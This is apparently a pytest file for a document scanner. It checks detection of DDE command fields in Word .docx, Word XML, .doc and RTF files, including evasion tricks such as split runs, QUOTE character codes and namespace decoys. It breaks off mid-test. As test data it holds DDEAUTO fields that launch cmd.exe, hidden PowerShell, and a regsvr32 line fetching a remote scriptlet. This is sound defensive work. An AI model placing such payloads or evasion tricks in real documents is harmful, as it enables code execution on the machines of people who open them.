"""DDE commands in Word fields: .docx, Word XML, .doc and RTF."""
import hashlib
import struct
import tracemalloc

import pytest

from zscan import documents, fields
from zscan.fields import Field
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from samples import (W_NS, build_cfb, build_docx, build_word97, field_runs, field_simple, make_zip, word_body)

CMD = 'DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe"'
SHOWN = "DDEAUTO field: c:\\windows\\system32\\cmd.exe /k calc.exe"
RUNS = "Document runs a command through DDE"
STARTS = "Document starts a program through DDE"
OFFICE = "Document has a DDE link to Office data"
SETTINGS = "application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"
HEADER = "application/vnd.openxmlformats-officedocument.wordprocessingml.header+xml"


@pytest.fixture(scope="module")
def scanner():
    return Scanner(YaraEngine(community=False), own_hashes=frozenset())


COMPLEX = "Document has fields too complex to read"
PADDED = "Document is padded past what can be checked"


def scan(scanner, tmp_path, data, name):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def found(findings) -> dict:
    return {f.title: f for f in findings}


def docx(body: str, **kw) -> dict:
    return found(documents.ooxml_findings(build_docx(body, **kw)))


def instructions(fs) -> list:
    return [f.instruction() for f in fs]


# ---------------------------------------------------------------- reading instructions

@pytest.mark.parametrize("text, words", [
    ('DDEAUTO c:\\\\windows\\\\cmd.exe "/k calc"', ["DDEAUTO", "c:\\windows\\cmd.exe", "/k calc"]),
    ('DDE "C:\\\\Program Files\\\\x.exe" "say \\"hi\\"" \\a \\* MERGEFORMAT',
     ["DDE", "C:\\Program Files\\x.exe", 'say "hi"', "\\a", "\\*", "MERGEFORMAT"]),
    ('  QUOTE   "unclosed text', ["QUOTE", "unclosed text"]),          # to the end
    ('DDE "\\a b" \\a', ["DDE", "a b", "\\a"]),                       # a switch in quotes is text
    ("", []),
])
def test_arguments(text, words):
    assert fields.arguments(text) == words


# ---------------------------------------------------------------- Word 2007+ and Word XML

def test_a_field_split_across_runs():
    """Word splits an instruction into runs where formatting changes; exploit builders split
    "DDEAUTO" itself to dodge text searches."""
    got = docx(field_runs("DD", "EAUTO c:\\\\windows\\\\system32\\\\cmd.exe ", '"/k calc.exe"'))[RUNS]
    assert got.severity == 5 and got.detail == SHOWN and got.group == "dde"


def test_a_simple_field():
    got = docx(field_simple('DDE c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe"', result="!Error"))[RUNS]
    assert got.detail == "DDE field: c:\\windows\\system32\\cmd.exe /k calc.exe"


def test_any_namespace_prefix():
    assert RUNS in docx(field_runs(CMD, prefix="ns0"), prefix="ns0")


@pytest.mark.parametrize("raw", ["<![CDATA[" + CMD + "]]>", "&#68;DEAUTO c:\\\\windows\\\\"
                                 "system32\\\\cmd.exe &quot;/k calc.exe&quot;",
                                 CMD.replace("DDEAUTO", f"&#{'0' * 5000}68;DEAUTO").replace('"', "&quot;")])
def test_instruction_text_in_cdata_or_character_references(raw):
    body = ('<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>' + raw + '</w:instrText></w:r>'
            '<w:r><w:fldChar w:fldCharType="end"/></w:r>')
    assert docx(body)[RUNS].detail == SHOWN


def test_markup_in_comments_and_cdata_is_text():
    fake = field_runs(CMD)
    assert fields.xml_fields(f"<w:p><!-- {fake} --></w:p>") == []
    assert fields.xml_fields(f"<w:p><w:t><![CDATA[{fake}]]></w:t></w:p>") == []


def test_quote_fields_build_the_command():
    """{DDEAUTO {QUOTE 99 58 92 ...} "/c calc"}: character codes Word turns into text. What a nested
    field gives is taken as it is: a backslash in it is a backslash."""
    quote = field_runs("QUOTE 99 58 92 119 105 110 100 111 119 115 92 99 109 100 46 101 120 101", result="x")
    got = docx(field_runs("DDEAUTO ", quote, ' "/k calc.exe"'))[RUNS]
    assert got.detail == "DDEAUTO field (built from other fields): c:\\windows\\cmd.exe /k calc.exe"
    text = field_runs('QUOTE "c:\\\\windows\\\\system32\\\\cmd.exe"')
    assert docx(field_runs("DDEAUTO ", text, ' "/k calc.exe"'))[RUNS].detail.endswith(
        "c:\\windows\\system32\\cmd.exe /k calc.exe")


def test_other_nested_fields_stand_for_their_result():
    nested = field_runs("REF cmdline", result="cmd")
    assert RUNS in docx(field_runs("DDEAUTO ", nested, ' "/c calc"'))
    assert STARTS in docx(field_runs("DDEAUTO ", field_runs("REF x"), ' "/c calc"'))     # no result stored


@pytest.mark.parametrize("quote", [
    "quote 99 109 100",                                                 # field names ignore case
    " QUOTE  99  109 100 ",
    'QUOTE "cmd"', 'QUOTE"cmd"',
])
def test_quote_fields_however_written(quote):
    assert docx(field_runs("DDEAUTO ", field_runs(quote), ' "/c calc"'))[RUNS].detail.endswith("cmd /c calc")


def test_quote_text_of_several_words():
    got = docx(field_runs("DDEAUTO ", field_runs("QUOTE cmd.exe /c")))[RUNS]
    assert got.detail.endswith(": cmd.exe /c")
    # Character codes only when every word is one, and only for characters there are.
    assert docx(field_runs("DDEAUTO ", field_runs("QUOTE cmd 99")))[RUNS].detail.endswith(": cmd 99")
    f = fields.xml_fields(field_runs("DDE ", field_runs("QUOTE 9999999 0 99 1114112")))
    assert f[0].instruction() == "DDE c"


def test_a_field_type_built_by_a_field():
    """{{QUOTE "QUOTE"} 99 109 100}: Word works out the inner field first."""
    built = field_runs(field_runs('QUOTE "QUOTE"'), " 99 109 100")
    assert RUNS in docx(field_runs("DDEAUTO ", built, ' "/c calc"'))
    assert RUNS in docx(field_runs(field_runs('QUOTE "DDEAUTO"'), ' cmd "/c calc"'))


def nested(levels: int) -> str:
    f = field_runs("QUOTE 99 109 100")
    for _ in range(levels - 1):
        f = field_runs("QUOTE ", f)
    return field_runs("DDEAUTO ", f, ' "/c calc"')


def test_deeply_nested_quote_fields():
    got = docx(nested(fields.MAX_NESTING))
    assert got[RUNS].detail.endswith(": cmd /c calc") and COMPLEX not in got
    got = docx(nested(fields.MAX_NESTING + 1))
    assert RUNS not in got and got[COMPLEX].severity == 3 and got[COMPLEX].group == "dde"


def test_nested_text_is_evaluated_within_a_budget(monkeypatch):
    """A long text inside many QUOTE fields would be read again for each of them."""
    monkeypatch.setattr(fields, "MAX_EVALUATED", 50_000)
    chain = field_runs("QUOTE " + "a" * 20_000)
    for _ in range(3):
        chain = field_runs("QUOTE ", chain)
    assert COMPLEX not in docx(field_runs("REF ", chain))               # spent, but nothing left out
    got = docx(field_runs("REF ", chain) + field_runs("DDEAUTO ", field_runs("QUOTE cmd"), ' "/c calc"'))
    assert got[COMPLEX].severity == 3 and RUNS not in got               # the last QUOTE was not worked out


def test_fields_inside_results_are_fields_too():
    outer = field_runs("IF 1 = 1 ", result="")
    nested_in_result = outer.replace('<w:r><w:fldChar w:fldCharType="end"/></w:r>',
                                     field_runs(CMD) + '<w:r><w:fldChar w:fldCharType="end"/></w:r>')
    got = fields.xml_fields(nested_in_result)
    assert instructions(got) == ["IF 1 = 1 ", CMD]
    assert not any(isinstance(p, Field) for p in got[0].parts)


def test_unbalanced_fields():
    assert instructions(fields.xml_fields('<w:fldChar w:fldCharType="begin"/><w:instrText>DDE a b</w:instrText>')) == [
        "DDE a b"]
    assert fields.xml_fields('<w:fldChar w:fldCharType="end"/><w:fldChar w:fldCharType="separate"/></w:fldSimple>'
                             "<w:instrText>DDE a b</w:instrText>") == []


def test_too_many_fields(monkeypatch):
    """Fields past the limit are not read: that is reported, or a crowd of fields could hide one."""
    monkeypatch.setattr(fields, "MAX_FIELDS", 3)
    assert len(fields.xml_fields(field_runs("PAGE") * 10)) == 3
    assert docx(field_runs("PAGE") * 2) == {}
    assert docx(field_runs("PAGE") * 3 + field_runs(CMD))[COMPLEX].severity == 3
    assert len(fields.rtf_fields(rtf(b"{\\field{\\*\\fldinst IF " + b"{\\field{\\*\\fldinst PAGE}}" * 10 + b"}}"))) == 3


def test_long_instructions_are_cut():
    limit = fields.MAX_INSTRUCTION
    f = fields.xml_fields(field_runs("DDE ", "a" * 30_000, "b" * 30_000, "c" * 30_000, result="d" * 100_000))[0]
    assert len(f.instruction()) == limit
    assert sum(map(len, f.parts)) == len(f.result) == limit
    f = Field(parts=["DDE " + "a" * (limit - 14), Field(result="b" * 100), "c"])
    assert len(f.instruction()) == limit


def test_nothing_is_evaluated_past_the_cut():
    class Trap(Field):
        def value(self, *_):
            raise AssertionError("evaluated")
    assert len(Field(parts=["a" * fields.MAX_INSTRUCTION, Trap()]).instruction()) == fields.MAX_INSTRUCTION


def test_only_word_markup_counts():
    """Word skips markup in other namespaces, so it can't end a field early or stand in for an attribute."""
    x = 'xmlns:x="urn:x"'
    runs = field_runs(CMD)
    decoy = runs.replace("<w:instrText", f'<x:fldChar {x} x:fldCharType="end"/><w:instrText')
    assert docx(decoy)[RUNS].detail == SHOWN
    decoy = runs.replace('w:fldCharType="begin"', f'w:fldCharType="begin" {x} x:fldCharType="end" fldCharType="end"')
    assert decoy != runs and docx(decoy)[RUNS].detail == SHOWN
    decoy = runs.replace("<w:instrText", f'<x:fldChar {x} w:fldCharType="end"/><w:instrText')
    assert docx(decoy)[RUNS].detail == SHOWN                            # Word's attribute, but not Word's element
    decoy = runs.replace('w:fldCharType="begin"', f'{x} x:fldCharType="end" w:fldCharType="begin"')
    assert decoy != runs and docx(decoy)[RUNS].detail == SHOWN
    decoy = field_runs("DDEAUTO ", f'<w:r><x:instrText {x}>decoy</x:instrText></w:r>', 'cmd "/c calc"')
    assert docx(decoy)[RUNS].detail == "DDEAUTO field: cmd /c calc"
    assert docx(runs, prefix="word") == {}                              # w: isn't declared: not XML Word reads
    decoy = field_runs("DDEAUTO ", f'<w:r><x:instrText {x}>decoy</x:instrText></w:r>', 'cmd "/c calc"')
    body = word_body(decoy).replace(b'xmlns:w="' + W_NS.encode() + b'"', b"xmlns:w = '" + W_NS.encode() + b"'")
    assert body != word_body(decoy)                                     # the namespace declared in single quotes
    assert docx("", parts={"word/document.xml": body})[RUNS].detail == "DDEAUTO field: cmd /c calc"
    # Names can hold any letter, combining accents too.
    decoy = runs.replace("<w:fldChar ", '<w:fldChar x:e\u0301="1" ').replace("w:", "w\u0301:")
    assert docx(decoy, prefix="w\u0301")[RUNS].detail == SHOWN
    # A Word namespace written with a character reference is still Word's.
    body = word_body(field_runs(CMD)).replace(b"wordprocessingml", b"word&#112;rocessingml")
    decoy = body.replace(b"<w:body>", b'<w:body xmlns:v="' + W_NS.encode() + b'">')
    assert decoy != body and RUNS in found(documents.ooxml_findings(build_docx("", parts={"word/document.xml": decoy})))


def test_text_runs_in_an_instruction_are_not_part_of_it():
    f = fields.xml_fields(field_runs("DDEAUTO ", "<w:r><w:t>decoy</w:t></w:r>", "cmd", result="r"))[0]
    assert f.instruction() == "DDEAUTO cmd" and f.result == "r"


def test_comments_inside_an_instruction():
    raw = field_runs("@").replace("@", 'DDE<!-- a > b <w:fldChar w:fldCharType="end"/> -->AUTO cmd "/c calc"')
    assert docx(raw)[RUNS].detail.endswith("cmd /c calc")


def test_a_simple_field_holding_another():
    inner = field_runs("PAGE", result="1")
    got = fields.xml_fields('<w:fldSimple w:instr="DDE notepad x">' + inner + "</w:fldSimple>")
    assert instructions(got) == ["DDE notepad x", "PAGE"]
    got = fields.xml_fields('<w:fldSimple w:instr="DDE notepad x"><w:fldSimple w:instr="PAGE"/><w:r><w:t>1</w:t></w:r>'
                            "</w:fldSimple>")
    assert [(f.instruction(), f.result) for f in got] == [("DDE notepad x", "1"), ("PAGE", "")]


def test_fields_in_any_word_part():
    """Headers, and a main document named anything: Word finds parts by their content types."""
    assert RUNS in docx("", parts={"word/header1.xml": word_body(field_runs(CMD))}, types={"word/header1.xml": HEADER})
    assert RUNS in docx(field_runs(CMD), main="x/y/zz.xml")
    assert docx("", parts={"customXml/item1.xml": word_body(field_runs(CMD))}) == {}


def test_word_parts_declared_by_extension():
    data = make_zip({"[Content_Types].xml": b'<Types><Default Extension="bin" ContentType="application/'
                                            b'vnd.ms-word.document.macroEnabled.main+xml"/></Types>',
                     "word/document.bin": word_body(field_runs(CMD))})
    assert RUNS in found(documents.ooxml_findings(data))


@pytest.mark.parametrize("instruction, title, severity", [
    ('DDEAUTO "C:\\\\Users\\\\Public\\\\tool.exe" go', STARTS, 4),
    ('DDE "C:\\\\Users\\\\Public\\\\tool.exe" go', STARTS, 3),
    ('DDEAUTO Excel "C:\\\\Data\\\\Book1.xlsx" "Sheet1!R1C1" \\a', OFFICE, 1),
    ('DDEAUTO "C:\\\\Program Files\\\\Office\\\\EXCEL.EXE" "x.xlsx"', STARTS, 4),
    ('DDEAUTO "C:\\\\Users\\\\Public\\\\excel" "x.xlsx"', STARTS, 4),              # a program with Excel's name
    ("DDEAUTO MSEXCEL \"\\\\..\\\\..\\\\..\\\\Windows\\\\System32\\\\regsvr32 /s /n /u /i:http://192.0.2.1/x.sct "
     'scrobj.dll"', RUNS, 5),
    ('ddeauto C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\POWERSHELL.EXE "-nop -w hidden"', RUNS, 5),
    ('DDE "" ""', STARTS, 3),
])
def test_what_a_dde_field_starts(instruction, title, severity):
    got = docx(field_runs(instruction))
    assert list(got) == [title] and got[title].severity == severity


def test_a_dde_field_marked_to_update_on_opening():
    got = docx(field_runs('DDE "C:\\\\Users\\\\Public\\\\tool.exe" go', dirty=True))[STARTS]
    assert got.severity == 4 and got.detail.endswith("(as the document opens)")
    settings = b'<w:settings xmlns:w="x"><w:updateFields w:val="true"/></w:settings>'
    got = docx(field_runs('DDE "C:\\\\Users\\\\Public\\\\tool.exe" go'), parts={"word/settings.xml": settings},
               types={"word/settings.xml": SETTINGS})[STARTS]
    assert got.severity == 4


def test_other_fields_are_left_alone():
    body = (field_runs("PAGE") + field_runs('HYPERLINK "https://example.com"') + field_simple("DATE \\@ yyyy")
            + field_runs("DDEX cmd x"))
    assert docx(body) == {}


def test_the_same_field_twice_is_reported_once():
    assert len(documents.ooxml_findings(build_docx(field_runs(CMD) * 3))) == 1


def test_a_docx_with_dde(scanner, tmp_path):
    rep = scan(scanner, tmp_path, build_docx(field_runs(CMD) + field_runs('DDE "C:\\\\x\\\\a.exe" b')), "invite.docx")
    assert rep.verdict == "malicious" and rep.score == 100
    assert {f.title for f in rep.findings} >= {RUNS, STARTS}


def word2003(body: str, pi: bool = True) -> bytes:
    head = '<?mso-application progid="Word.Document"?>' if pi else ""
    return (f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>{head}<w:wordDocument xmlns:w="http://schemas.'
            f'microsoft.com/office/word/2003/wordml"><w:body><w:p>{body}</w:p></w:body></w:wordDocument>').encode()


@pytest.mark.parametrize("codec, mark", [("utf-16-le", b""), ("utf-16-be", b""),
                                         ("utf-16-le", b"\xff\xfe"), ("utf-16-be", b"\xfe\xff")])
def test_utf16_parts(codec, mark):
    """Office reads UTF-16 parts too, with or without a byte order mark."""
    main = mark + word_body(field_runs(CMD)).decode().replace('encoding="UTF-8"', 'encoding="UTF-16"').encode(codec)
    settings = mark + (f'<?xml version="1.0" encoding="UTF-16"?><w:settings xmlns:w="{W_NS}"><w:updateFields w:val="true"/>'
                       "</w:settings>").encode(codec)
    data = build_docx(field_runs('DDE notepad "x"'), parts={"word/document.xml": main, "word/settings.xml": settings},
                      types={"word/settings.xml": SETTINGS})
    got = found(documents.ooxml_findings(data))
    assert got[RUNS].detail == SHOWN
    got = found(documents.ooxml_findings(build_docx(field_runs('DDE notepad "x"'), parts={"word/settings.xml": settings},
                                                    types={"word/settings.xml": SETTINGS})))
    assert got[STARTS].severity == 4                                    # settings in UTF-16 still update fields


@pytest.mark.parametrize("setting, severity", [('<w:updateFields w:val="true"/>', 4), ("<w:updateFields w:val='1'/>", 4),
                                               ('<w:updateFields w:val="on"/>', 4), ("<w:updateFields/>", 4),
                                               ('<w:updateFields w:val="false"/>', 3), ('<w:updateFields w:val="0"/>', 3),
                                               ('<w:updateFields w:val="false"></w:updateFields>', 3),
                                               ('<w:updateFields x:val="false" w:val="true"/>', 4)])
def test_update_fields_setting(setting, severity):
    xml = f'<w:settings xmlns:w="{W_NS}">{setting}</w:settings>'.encode()
    data = dict(parts={"word/settings.xml": xml}, types={"word/settings.xml": SETTINGS})
    assert docx(field_runs("DDE notepad x"), **data)[STARTS].severity == severity
    flat = word2003(field_runs("DDE notepad x") + setting)
    assert found(fields.word_xml_findings(flat))[STARTS].severity == severity
    off = f'<w:settings xmlns:w="{W_NS}"><w:updateFields w:val="0"/></w:settings>'.encode()             # another part's
    got = docx(field_runs("DDE notepad x"), parts={"word/settings.xml": xml, "word/z.xml": off},
               types={"word/settings.xml": SETTINGS, "word/z.xml": SETTINGS})
    assert got[STARTS].severity == severity


def test_a_flat_package_without_its_processing_instruction():
    data = (b'<pkg:package xmlns:pkg="http://schemas.microsoft.com/office/2006/xmlPackage"><pkg:part>'
            + field_runs(CMD).encode() + b"</pkg:part></pkg:package>")
    assert fields.is_word_xml(data) and RUNS in found(fields.word_xml_findings(data))


@pytest.mark.parametrize("types, name", [("[Content_Types].xml", "word/doc.xml"), ("[content_types].XML", "Word/DOC.xml")])
def test_part_names_ignore_case(types, name):
    data = make_zip({types: b'<Types><Override PartName="/WORD/Doc.XML" ContentType="application/vnd.openxmlformats-'
                            b'officedocument.wordprocessingml.document.main+xml"/></Types>',
                     name: word_body(field_runs(CMD))})
    assert RUNS in found(documents.ooxml_findings(data))


def test_parts_too_big_to_read(monkeypatch):
    """The start of a big part is still read. One padded with text that packs to nothing is reported:
    that hides what comes after it, and no real document looks like it."""
    monkeypatch.setattr(documents, "MAX_PART", 3000)
    words = "".join(f"<w:r><w:t>{hashlib.sha256(bytes([i])).hexdigest()}</w:t></w:r>" for i in range(200))
    assert list(docx(field_runs(CMD) + words)) == [RUNS]
    assert docx(words + field_runs(CMD)) == {}                          # big, but a document: the archive check notes it
    padding = " " * 1_000_000
    assert docx(padding + field_runs(CMD))[PADDED].severity == 3
    assert set(docx(field_runs(CMD) + padding)) == {RUNS, PADDED}


def test_parts_too_big_together(monkeypatch):
    """However they pack, parts past the limit for a whole file are not read, and that is reported."""
    monkeypatch.setattr(documents, "MAX_PARTS", 10_000)
    body = {f"word/header{i}.xml": word_body(field_runs(CMD if i == 9 else "PAGE")) for i in range(10)}
    few = {n: b for n, b in body.items() if n != "word/header9.xml"}
    assert docx("", parts=few, types=dict.fromkeys(few, HEADER)) == {}
    filler = {f"word/a{i}.xml": word_body(hashlib.sha512(bytes([i])).hexdigest() * 20) for i in range(5)}
    got = docx("", parts={**filler, **body}, types=dict.fromkeys({**filler, **body}, HEADER))
    assert list(got) == [PADDED] and "word/" in got[PADDED].detail


def test_hostile_markup_needs_little_memory():
    """A few kilobytes of spaces, packed, are megabytes inside one tag. A pattern that keeps a note of
    each character on the way needs gigabytes for them."""
    names = "".join(f'a{i}="" ' for i in range(200_000))
    for filler in (" " * 1_000_000, 'a="" ' * 200_000, "'\"' " * 200_000, 'x:instr="" ' * 100_000, names):
        tracemalloc.start()
        try:
            fields.xml_fields(f'<w:document xmlns:w="{W_NS}"><w:fldChar {filler} w:fldCharType="begin"/>')
            peak = tracemalloc.get_traced_memory()[1]
        finally:
            tracemalloc.stop()
        assert peak < 10_000_000


def test_word_xml(scanner, tmp_path):
    data = word2003(field_runs(CMD))
    assert fields.is_word_xml(data) and fields.is_word_xml(word2003("", pi=False))
    rep = scan(scanner, tmp_path, data, "report.xml")
    assert rep.verdict == "malicious" and RUNS in {f.title for f in rep.findings}
    utf16 = data.decode().replace('encoding="UTF-8"', 'encoding="UTF-16"').encode("utf-16")
    assert RUNS in found(fields.word_xml_findings(utf16)) and fields.is_word_xml(utf16)


def test_flat_word_xml_package():
    data = ('<?xml version="1.0"?><?mso-application progid="Word.Document"?><pkg:package xmlns:pkg="http://schemas.'
            'microsoft.com/office/2006/xmlPackage"><pkg:part pkg:name="/word/document.xml"><pkg:xmlData>'
            + word_body(field_runs(CMD)).decode().split("?>", 1)[1] + "</pkg:xmlData></pkg:part></pkg:package>")
    assert fields.is_word_xml(data.encode()) and RUNS in found(fields.word_xml_findings(data.encode()))


def test_other_xml_is_not_word_xml(scanner, tmp_path):
    data = b'<?xml version="1.0"?><config><item>' + field_runs(CMD).encode() + b"</item></config>"
    assert not fields.is_word_xml(data)
    assert RUNS not in {f.title for f in scan(scanner, tmp_path, data, "config.xml").findings}


# ---------------------------------------------------------------- Word 97-2003

def doc_found(data: bytes) -> dict:
    return found(fields.doc_findings(data))


def test_doc_8bit_text():
    got = doc_found(build_word97(f"Invoice \x13 {CMD} \x14!Error\x15 attached"))[RUNS]
    assert got.detail == SHOWN


def test_doc_utf16_text():
    assert RUNS in doc_found(build_word97((f"請求書 \x13 {CMD} \x14\x15", True)))


def test_doc_pieces_in_any_order():
    """A fast-saved document keeps its pieces wherever they were appended; the piece table orders them."""
    data = build_word97("x \x13 DDEAU", ("TO c:\\\\windows\\\\system32\\\\cmd.exe", True), ' "/k calc.exe" \x14\x15',
                        order=[2, 0, 1])
    assert doc_found(data)[RUNS].detail == SHOWN


def test_doc_formatting_before_the_piece_table():
    assert RUNS in doc_found(build_word97(f"\x13{CMD}\x15", prc=b"\x03\x08\x01\x00"))


def test_doc_with_a_0table():
    assert RUNS in doc_found(build_word97(f"\x13{CMD}\x15", table="0Table"))


def test_doc_quote_fields():
    assert doc_found(build_word97('\x13DDEAUTO \x13QUOTE 99 109 100\x14\x15 "/c calc"\x14\x15'))[RUNS].detail == (
        "DDEAUTO field (built from other fields): cmd /c calc")


def test_encrypted_doc_is_not_read():
    assert fields.doc_findings(build_word97(f"\x13{CMD}\x15", encrypted=True)) == []


FIELD = f"\x13{CMD}\x15"
# A piece table with one 8-bit piece, the whole text.
PIECES = b"\x02" + struct.pack("<I", 20) + struct.pack("<II", 0, len(FIELD)) + struct.pack("<HIH", 0, 2048 | 0x40000000, 0)


def test_a_piece_table_longer_than_its_stream():
    assert RUNS in found(fields.doc_findings(build_word97(FIELD, clx=PIECES)))
    longer = b"\x02" + struct.pack("<I", 5000) + PIECES[5:]
    assert RUNS in found(fields.doc_findings(build_word97(FIELD, clx=longer)))


def test_document_text_is_bounded(monkeypatch):
    monkeypatch.setattr(fields, "MAX_TEXT", 4)
    assert fields.doc_findings(build_word97("abc", FIELD)) == []


@pytest.mark.parametrize("damage", [
    dict(nfib=0x65),                                        # Word 95: another layout
    dict(fc_clx=100_000),                                   # the piece table outside the table stream
    dict(clx=b"\x02" + struct.pack("<I", 4) + bytes(4)),    # a piece table of no pieces
    dict(clx=b"\x01\xfd\xff" + bytes(8)),                   # formatting of a negative size (-3: no way past it)
    dict(clx=b"\x07" + PIECES[1:]),                         # not a piece table
    dict(pairs=33),                                         # a FIB too short to say where the pieces are
    dict(stream="0Table"),                                  # the table stream the FIB names is missing
    dict(clx=b"\x02" + struct.pack("<I", 16) + struct.pack("<IIHIH", 0, 50, 0, 0x7FFFFFFF, 0)),   # text far away
])
def test_damaged_docs(damage):
    assert fields.doc_findings(build_word97(f"\x13{CMD}\x15", **damage)) == []


def test_a_fib_cut_short():
    assert fields.doc_findings(build_cfb({"WordDocument": b"\xec\xa5\xc1\x00" + bytes(40), "1Table": bytes(512)})) == []


def test_not_a_word_document():
    assert fields.doc_findings(build_cfb({"Workbook": bytes(512)})) == []
    assert fields.doc_findings(b"not ole") == []


def test_a_doc_with_dde(scanner, tmp_path):
    rep = scan(scanner, tmp_path, build_word97(f"Dear customer \x13{CMD}\x14\x15"), "letter.doc")
    assert rep.verdict == "malicious" and RUNS in {f.title for f in rep.findings}


# ---------------------------------------------------------------- RTF

def rtf(body: bytes) -> bytes:
    return b"{\\rtf1\\ansi\\deff0 {\\fonttbl{\\f0 Times;}}" + body + b"}"


def rtf_found(body: bytes) -> dict:
    return found(fields.rtf_findings(rtf(body)))


RTF_CMD = b'DDEAUTO c:\\\\\\\\windows\\\\\\\\system32\\\\\\\\cmd.exe "/k calc.exe"'


def test_rtf_field():
    got = rtf_found(b"{\\field{\\*\\fldinst " + RTF_CMD + b"}{\\fldrslt !Error}}")[RUNS]
    assert got.detail == SHOWN


def test_rtf_field_broken_up_by_groups_and_control_words():
    body = (b"{\\field\\flddirty{\\*\\fldinst {\\rtlch\\fcs1 \\af0 DD}{\\insrsid123 E}\\'41UTO "
            b"c:\\\\\\\\windows\\\\\\\\sys{\\*\\bkmkstart x}tem32\\\\\\\\\\u99?md.exe \"/k calc.exe\"}{\\fldrslt }}")
    assert rtf_found(body)[RUNS].detail == SHOWN


def test_rtf_unicode_fallback_is_skipped():
    body = b"{\\field{\\*\\fldinst \\uc2 DDEAUTO \\u99\\'3f\\'3fmd \"/c calc\"}}"
    assert rtf_found(body)[RUNS].detail == "DDEAUTO field: cmd /c calc"


def test_rtf_control_words_in_any_case():
    assert RUNS in rtf_found(b"{\\FIELD{\\*\\FLDINST " + RTF_CMD + b"}}")


def test_rtf_nested_quote_field():
    body = b'{\\field{\\*\\fldinst DDEAUTO {\\field{\\*\\fldinst QUOTE 99 109 100}{\\fldrslt x}} "/c calc"}}'
    assert rtf_found(body)[RUNS].detail == "DDEAUTO field (built from other fields): cmd /c calc"


def test_rtf_field_text_that_is_not_a_field():
    """The RTF specification shows \\field as text: an escaped backslash, then the word."""
    assert fields.rtf_fields(rtf(b"\\\\field{\\\\*\\\\fldinst " + RTF_CMD + b"}")) == []
    assert rtf_found(b"\\\\\\field{\\*\\fldinst " + RTF_CMD + b"}") != {}


def test_rtf_destinations_that_are_not_the_instruction():
    body = b"{\\field{\\*\\fldinst DDEAUTO {\\*\\datafield 636d64}{\\pict 636d64} x}{\\fldrslt cmd}}"
    assert fields.rtf_fields(rtf(body))[0].instruction() == "DDEAUTO  x"


def test_rtf_binary_data_is_skipped():
    body = b"{\\field{\\*\\fldinst DDEAUTO \\bin5 }{\\{x cmd \"/c calc\"}}"
    assert rtf_found(body)[RUNS].detail == "DDEAUTO field: cmd /c calc"


def test_rtf_groups_nested_too_deep(monkeypatch):
    """Groups past the limit are not followed, but the ones they stand in still end where they end."""
    monkeypatch.setattr(fields, "MAX_GROUPS", 5)
    deep = b"{" * 50 + b"}" * 50
    assert RUNS in rtf_found(b"{\\field{\\*\\fldinst " + deep + RTF_CMD + deep + b"}{\\fldrslt x}}")
    f, = fields.rtf_fields(rtf(b"{\\field{\\*\\fldinst DDE a" + deep + b" b}{\\fldrslt x" + deep + b"y}}"))
    assert (f.instruction(), f.result) == ("DDE a b", "xy")


def test_rtf_cut_short():
    assert fields.rtf_fields(rtf(b"{\\field{\\*\\fldinst DDE cmd /c")[:-1]) != []


def test_rtf_document(scanner, tmp_path):
    data = rtf(b"Please enable editing. {\\field{\\*\\fldinst " + RTF_CMD + b"}{\\fldrslt }}")
    rep = scan(scanner, tmp_path, data, "order.rtf")
    assert rep.verdict == "malicious" and RUNS in {f.title for f in rep.findings}


@pytest.mark.parametrize("body, flagged", [(b"{\\object\\objupdate\\objemb{\\*\\objdata 01}}", True),
                                           (b"The \\\\objupdate control word {\\object}", False),
                                           (b"\\\\\\objupdate{\\object}", True),
                                           (b"{\\object\\objupdated}", False)])
def test_rtf_objupdate_is_a_control_word(body, flagged):
    titles = {f.title for f in documents.rtf_findings(rtf(body))}
    assert ("RTF object set to update itself on opening" in titles) == flagged


@pytest.mark.parametrize("body, instruction", [
    (rb"{\field{\*\fldinst DDE a b}{\fldrslt {\fldinst cmd}}}", "DDE a b"),        # an instruction in the result
    (rb"{\field{\*\fldinst DDE a b {\pict {\*\fldinst cmd}}}}", "DDE a b "),       # or in a picture
    (rb"{\field junk {\*\fldinst DDE a b}}", "DDE a b"),                          # text outside both
    (rb"{\field{\*\fldinst DDE a\par b}}", "DDE a b"),                            # a paragraph ends the word
    (rb"{\field{\*\fldinst DDE \uc1\u99\~md}}", "DDE cmd"),                       # a symbol as the fallback
    (rb"{\field{\*\fldinst DDE \uc2\u99??md}}", "DDE cmd"),
    (rb"{\field{\*\fldinst DDE \u-28589?}}", "DDE " + chr(65536 - 28589)),        # above 32767 as negative
])
def test_rtf_field_instructions(body, instruction):
    assert [f.instruction() for f in fields.rtf_fields(rtf(body))] == [instruction]


def test_rtf_result_inside_an_instruction():
    f, = fields.rtf_fields(rtf(rb"{\field{\*\fldinst DDE a {\fldrslt x}b}}"))
    assert f.instruction() == "DDE a b" and f.result == ""


@pytest.mark.parametrize("body, instructions", [
    (rb"{\field{\*\fldinst PAGE}{\fldrslt {\shp{\*\shpinst{\shptxt {\field{\*\fldinst DDE a b}}}}}}}",
     ["PAGE", "DDE a b"]),                                                  # in a text box in a result
    (rb"{\field{\*\fldinst PAGE {\footnote {\field{\*\fldinst DDE a b}}}1}}", ["PAGE 1", "DDE a b"]),
    (rb"{\field{\*\fldinst PAGE}{\fldrslt {\*\field{\*\fldinst DDE a b}}}}", ["PAGE", "DDE a b"]),
])
def test_rtf_fields_in_text_that_is_not_the_field_s_own(body, instructions):
    """Fields in a shape or a footnote inside a field are fields of the document all the same."""
    got = fields.rtf_fields(rtf(body))
    assert [f.instruction() for f in got] == instructions
    assert not any(f.built() for f in got)


def test_rtf_dirty_field():
    assert rtf_found(rb"{\field\flddirty{\*\fldinst DDE notepad x}}")[STARTS].severity == 4


def test_switches_are_not_arguments():
    got = docx(field_runs("DDE notepad \\* MERGEFORMAT"))[STARTS]
    assert got.detail == "DDE field: notepad (when its fields are updated)"


def test_control_characters_are_not_shown():
    got = docx(field_runs("DDEAUTO ", field_runs("QUOTE 99 109 100 1"), " x"))[STARTS]
    assert got.detail == "DDEAUTO field (built from other fields): cmd x (as the document opens)"


def test_several_dde_fields_count_once(scanner, tmp_path):
    data = build_docx(field_runs("DDEAUTO notepad x") + field_runs("DDE write y"))
